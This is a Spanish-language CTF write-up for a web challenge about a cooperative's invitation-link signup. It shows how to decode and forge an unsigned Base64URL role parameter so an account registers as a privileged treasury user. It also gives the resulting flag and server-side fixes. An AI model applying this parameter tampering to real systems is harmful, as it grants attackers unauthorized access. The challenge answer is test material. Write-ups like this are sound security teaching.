# Reto 64 · WEB · «Primer día: Cooperativa Samán» (46 pts) — Reporte #293

- **Evento:** CTF Noche Bug-ena de VDP.DO · Grupo AREPATECH
- **Reto / cid:** 64 / 70 (WEB, 46 pts)
- **Reporte:** #293 · REPORTE ACEPTADO · EXCELENTE (100 %)
- **Enviado por:** Daniel (@nosedimetuxd) · 23 dic 2026, 05:28:01 GMT-5
- **Estado:** Resuelto por el grupo (puntos canjeados)

> **Veredicto de Meow-Meow:** Reporte aceptado. El hallazgo está bien identificado y documentado: decodifican el código del enlace, muestran el cambio de equipo y rol, demuestran que la cuenta se crea con ese cargo y llegan a la bóveda con la clave, con una causa y una remediación en servidor bien planteadas. Como mejora menor, el reuso del enlace y la falta de verificación del correo ya vienen dados en el enunciado, así que no hace falta apoyarse en ellos como parte del hallazgo.

---
# Primer día: Cooperativa Samán

## Resumen

El flujo de alta mediante enlace de bienvenida (`GET /invitacion?c=...` y `POST /invitacion`) confía en un parámetro `c` que contiene un objeto JSON codificado únicamente en **Base64URL sin firma criptográfica ni verificación en servidor** (`{"equipo":"atencion","rol":"auxiliar","vence":"2027-01-29"}`). Mientras una cuenta creada con el enlace original (`auxiliar` de `atencion`) recibe `HTTP 403` al intentar entrar a `/tesoreria`, cualquier persona puede modificar el JSON a `{"equipo":"tesoreria","rol":"titular","vence":"2027-01-29"}`, codificarlo en Base64URL y registrarse mediante `POST /invitacion` directamente como **Titular de Tesorería**, accediendo a `/tesoreria/boveda` y obteniendo la clave vigente de la bóveda de El Parque: **`VDP{lote8_w17_i5j6qua8vydkfa}`**.

## Pasos para reproducir

Base: `https://e7b73979dc87.vpd.do`, enlace original `/invitacion?c=eyJlcXVpcG8iOiJhdGVuY2lvbiIsInJvbCI6ImF1eGlsaWFyIiwidmVuY2UiOiIyMDI3LTAxLTI5In0`.

1. Decodificar el parámetro `c` del enlace de bienvenida (Base64URL):
  ```text
  {"equipo":"atencion","rol":"auxiliar","vence":"2027-01-29"}
  ```

2. Comprobar el comportamiento normal registrando una cuenta con el enlace original (`POST /invitacion` con `_csrf`, `c`, `nombre`, `correo=aux1@saman.test`, `clave`):
  - Inicia sesión en `GET /panel`.
  - `GET /tesoreria` devuelve **`HTTP 403`** (la cuenta `auxiliar` de `atencion` no tiene acceso).
  - `GET /equipos` muestra el código interno del área objetivo: `Código interno: tesoreria` y el rol superior `Titular`.

3. Construir un parámetro `c` manipulado para `tesoreria` / `titular`:
  ```json
  {"equipo":"tesoreria","rol":"titular","vence":"2027-01-29"}
  ```

Codificado en Base64URL (sin relleno `=`):
  ```text
  eyJlcXVpcG8iOiJ0ZXNvcmVyaWEiLCJyb2wiOiJ0aXR1bGFyIiwidmVuY2UiOiIyMDI3LTAxLTI5In0
  ```

4. Abrir `GET /invitacion?c=eyJlcXVpcG8iOiJ0ZXNvcmVyaWEiLCJyb2wiOiJ0aXR1bGFyIiwidmVuY2UiOiIyMDI3LTAxLTI5In0`:
  - La página muestra `Equipo: Tesorería` (`data-equipo="tesoreria"`) y `Rol: Titular` (`data-rol="titular"`).

5. Enviar `POST /invitacion` con `_csrf`, el nuevo `c`, `nombre=Tesorería Test`, `correo=tes1@saman.test` y `clave=ClaveSegura2027!`.
  - El servidor crea la cuenta con el rol privilegiado y redirige a `GET /panel` (`200 OK`), mostrando el enlace a `/tesoreria`.

6. Acceder a `GET /tesoreria` (`200 OK`, arqueo de las sedes) y luego a `GET /tesoreria/boveda` (`200 OK`, «Solo titular de Tesorería · Bóveda de El Parque»), donde figura:
  - `Clave vigente`: **`VDP{lote8_w17_i5j6qua8vydkfa}`**

## Impacto

- **Escalamiento de privilegios en el registro**: cualquier atacante puede autoprovisionarse cuentas con el rol más alto de cualquier equipo (`tesoreria` / `titular`), accediendo al arqueo financiero de las tres sedes (`$ 48.350.000`, `$ 31.720.000`, `$ 19.485.000`) y a la clave vigente de la bóveda de El Parque.
- **Abuso repetible**: al no invalidarse el enlace ni vincularse a un destinatario, es posible crear múltiples cuentas privilegiadas con distintos correos.

## Remediación sugerida

- **Causa principal (tokens opacos o firmados y verificación en servidor)**: no confiar en atributos de autorización (`equipo`, `rol`) enviados en Base64 sin firma desde el cliente. Sustituir el parámetro `c` por un **token aleatorio opaco** almacenado en el servidor (asociado a `equipo`, `rol`, `correo`, `vence` y `usado`), o bien firmar el payload con **HMAC-SHA256** verificado en el servidor antes de mostrar y procesar `/invitacion`.
- **Refuerzo adicional**: hacer las invitaciones de **un solo uso** ligadas al correo corporativo asignado por Gestión Humana y exigir aprobación adicional antes de activar cuentas de `titular` en `tesoreria`.

## Referencias

- OWASP Top 10 (2021) – A01:2021 Broken Access Control / A08:2021 Software and Data Integrity Failures.
- CWE-345: Insufficient Verification of Data Authenticity.
- CWE-269: Improper Privilege Management.
